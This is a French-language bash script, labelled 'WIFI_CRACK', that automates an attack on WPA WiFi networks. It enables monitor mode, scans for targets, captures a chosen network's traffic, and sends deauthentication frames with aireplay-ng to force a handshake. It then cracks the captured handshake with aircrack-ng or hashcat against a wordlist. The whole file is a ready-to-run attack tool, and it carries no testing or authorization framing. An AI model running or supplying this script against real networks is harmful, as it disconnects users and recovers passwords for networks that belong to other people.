#!/bin/bash

# Vérifie si exécuté en root
if [ "$EUID" -ne 0 ]; then  
    echo "Ce script doit être lancé avec sudo"
    exit 1
fi

echo "Installation des prérequis"
#sudo apt update
#sudo apt install -y aircrack-ng hashcat hcxtools
#sudo apt install ruby -y
#sudo gem install lolcat
clear

# Arrêt des interfaces monitor déjà actives
airmon-ng stop wlan0mon >/dev/null 2>&1
airmon-ng stop wlan1mon >/dev/null 2>&1

# Création du dossier de travail (correction de la casse)
mkdir -p Wifi
cd Wifi
sleep 8

cat << "EOF" | lolcat
      $$\      $$\ $$$$$$\ $$$$$$$$\ $$$$$$\        $$$$$$\  $$$$$$$\   $$$$$$\   $$$$$$\  $$\   $$\ 
      $$ | $\  $$ |\_$$  _|$$  _____|\_$$  _|      $$  __$$\ $$  __$$\ $$  __$$\ $$  __$$\ $$ | $$  |
      $$ |$$$\ $$ |  $$ |  $$ |        $$ |        $$ /  \__|$$ |  $$ |$$ /  $$ |$$ /  \__|$$ |$$  / 
      $$ $$ $$\$$ |  $$ |  $$$$$\      $$ |        $$ |      $$$$$$$  |$$$$$$$$ |$$ |      $$$$$  /  
      $$$$  _$$$$ |  $$ |  $$  __|     $$ |        $$ |      $$  __$$< $$  __$$ |$$ |      $$  $$<   
      $$$  / \$$$ |  $$ |  $$ |        $$ |        $$ |  $$\ $$ |  $$ |$$ |  $$ |$$ |  $$\ $$ |\$$\  
      $$  /   \$$ |$$$$$$\ $$ |      $$$$$$\       \$$$$$$  |$$ |  $$ |$$ |  $$ |\$$$$$$  |$$ | \$$\ 
      \__/     \__|\______|\__|      \______|$$$$$$\\______/ \__|  \__|\__|  \__| \______/ \__|  \__|
                                             \______|                                                
                                                                                                     
EOF


echo "_________________________WIFI_CRACK"
echo "=================================================== Début du script d'attaque WiFi ==="

sleep 5
echo "____________________Bienvenue SudoMaster_______________"
ip link
#ifconfig

echo "Vous pouvez consulter le manuel du module via: aircrack-ng -h"

echo "========== Début du mode monitor =========="

# Demande à l’utilisateur de choisir une interface
echo -e "${GREEN}Interfaces disponibles:${NC}"
ip -o link show | awk -F': ' '{print $2}'
echo ""
read -p "👉 Entrez l'interface à utiliser (ex: eth0, wlan0): " input

# Vérifie si l’interface est valide
if ! ip link show "$input" > /dev/null 2>&1; then
  echo -e "${RED}Erreur: Interface $input introuvable.${NC}"
  exit 1
fi




#read -p "Tapez l'interface que vous souhaitez utiliser: " input

#if [ -z "$input" ]; then
 #   read -p "Saisissez une interface svp: " input
  #  if [ -z "$input" ]; then
   #     echo "Aucune interface spécifiée. Arrêt."
    #    exit 1
    #fi
#fi

# Active le mode monitor
airmon-ng start "$input"

# Nom de l'interface monitor
iface="${input}mon"

# Vérification que l'interface monitor existe
if ! ip link show "$iface" >/dev/null 2>&1; then
    echo "Erreur: l'interface monitor $iface n'a pas pu être créée"
    exit 1
fi

# Scan des réseaux
echo "Tapez ctrl+c pour arrêter le scan et sélectionner une cible"
echo "=========================================================="
sleep 5
sudo airodump-ng "$iface"

echo "=========== Saisissez les infos demandées ==========="
read -p "Saisissez le BSSID: " mac
read -p "Saisissez le channel: " chan
read -p "Nom du fichier de capture (sans extension): " capture_name

# Arrêt temporaire du mode monitor
airmon-ng stop "$iface"

# Redémarrage sur le canal spécifique
airmon-ng start "$input" 
#sudo iwconfig wlan0mon channel <NUM_CHANNEL>

# Lancement de l'écoute sur le réseau cible
gnome-terminal -- bash -c "airodump-ng -c $chan --bssid $mac -w $capture_name $iface; exec bash" &

# Attente pour permettre à airodump-ng de démarrer
sleep 15

# Lancement de l'attaque deauth
(sleep  15 && gnome-terminal -- bash -c "aireplay-ng --deauth 20 -a $mac $iface; exec bash") &

echo "Attaque de désauthentification lancée. Attendez la capture du handshake..."
echo "Appuyez sur Entrée lorsque 'WPA handshake' apparaît dans la fenêtre airodump-ng"
read -p ""

# Arrêt des processus
pkill -f "aireplay-ng"
pkill -f "airodump-ng"

echo "============= Début du crack avec aircrack-ng ==========="

# Demander la méthode d'attaque
echo "======================================================"
echo "Choisissez la méthode pour cracker le handshake :"
echo "1) aircrack-ng"
echo "2) hashcat"
read -p "Votre choix [1-2] : " choix

if [ "$choix" == "1" ]; then
    read -p "Entrez le chemin de votre wordlist : " wordlist
    aircrack-ng -w "$wordlist" "${capture_name}-01.cap"
elif [ "$choix" == "2" ]; then
    read -p "Entrez le chemin de votre wordlist : " wordlist
    # Conversion du .cap en format hashcat
    hcxpcapngtool -o hash.hc22000 "${capture_name}-01.cap"
    echo "Lancement de hashcat..."
    hashcat -m 22000 hash.hc22000 "$wordlist"
else
    echo "Choix invalide !"
fi

# Nettoyage
airmon-ng stop "$iface"
echo "Attaque terminée. Nettoyage effectué."
